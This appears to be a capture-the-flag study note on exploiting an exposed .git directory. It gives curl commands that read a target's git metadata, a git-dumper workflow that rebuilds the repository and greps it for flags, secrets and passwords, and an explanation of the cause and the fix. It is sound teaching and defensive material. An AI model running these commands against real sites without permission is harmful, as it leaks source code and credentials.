# Exposed `.git` directory

**Signs**: `GET /.git/HEAD` → `ref: refs/heads/main`; hint "all the changes kept", "old pages".

## Quick wins (no tools)
```bash
curl -s $T/.git/HEAD
curl -s $T/.git/config                 # remote URL, user
curl -s $T/.git/logs/HEAD              # every commit: hash, author, **message** (flags hide here)
curl -s $T/.git/COMMIT_EDITMSG
curl -s $T/.git/packed-refs
```

## What's inside `.git/` (know it by heart — ffuf won't find most of it)
| Path | Plain text? | What it tells you |
|---|---|---|
| `HEAD` | yes | current branch (`ref: refs/heads/main`) |
| `config` | yes | remote URL, sometimes creds (often a decoy) |
| `logs/HEAD` | yes | **every commit/checkout/reset: old hash, new hash, author, message** |
| `logs/refs/heads/<branch>` | yes | same, per branch |
| `COMMIT_EDITMSG` | yes | last commit message |
| `ORIG_HEAD`, `FETCH_HEAD` | yes | hashes from before a reset/merge/fetch → "thrown away" work |
| `refs/heads/<branch>`, `packed-refs` | yes | hash each branch points to |
| `description`, `info/exclude` | yes | rarely useful |
| `index` | binary | list of tracked filenames (`git ls-files` after dump) |
| `objects/xx/yyyy…` | zlib | commits, trees, file contents → needs git-dumper or zlib |

`logs/` is git's **reflog**: it keeps commits even after `git reset` / amend, which is why
"changes thrown away" still show up there.

## Dump and rebuild the repo
```bash
pip install git-dumper
git-dumper $T/.git/ out_repo            # tools/git-dumper.md
cd out_repo
git log --all --oneline --stat          # history, including "removed secret" commits
git log -p --all | grep -n 'flag{'      # diffs of every commit
git show <hash>                         # a specific commit
git stash list; git fsck --lost-found   # dangling objects
grep -rI 'flag{\|SECRET\|password' .
```
Works even without directory listing — git-dumper guesses object paths from refs and packs.

Manual object read (if you know a hash):
```bash
curl -s $T/.git/objects/ab/cdef... | python -c "import zlib,sys;print(zlib.decompress(sys.stdin.buffer.read()))"
```

Also check `/.svn/entries`, `/.svn/wc.db`, `/.hg/`, `/.DS_Store` (lists filenames; `python -m ds_store`).

Seen in: `leak4` (flag in the first commit message → `/.git/logs/HEAD`).

## Why it happens
The site was deployed with `git clone` (or by copying the project folder) into the web root, so
the `.git/` folder is served. It contains the full history: old commits, deleted files, commit
messages, sometimes credentials removed "later".
```bash
cd /var/www/html && git clone https://…/site.git .     # .git/ is now at http://site/.git/
```

## Fix
- Deploy build artefacts, not the repository; or block `/.git` (`location ~ /\.git { deny all; }`).
- A secret that was ever committed is leaked: rotate it (removing the commit isn't enough).

**Explain it (exam)**: "Exposed version-control repository (CWE-527/538): `/.git/` is publicly
readable; `/.git/logs/HEAD` reveals commit messages (and git-dumper restores the source). Fix: don't
serve `.git`, deploy only built files."
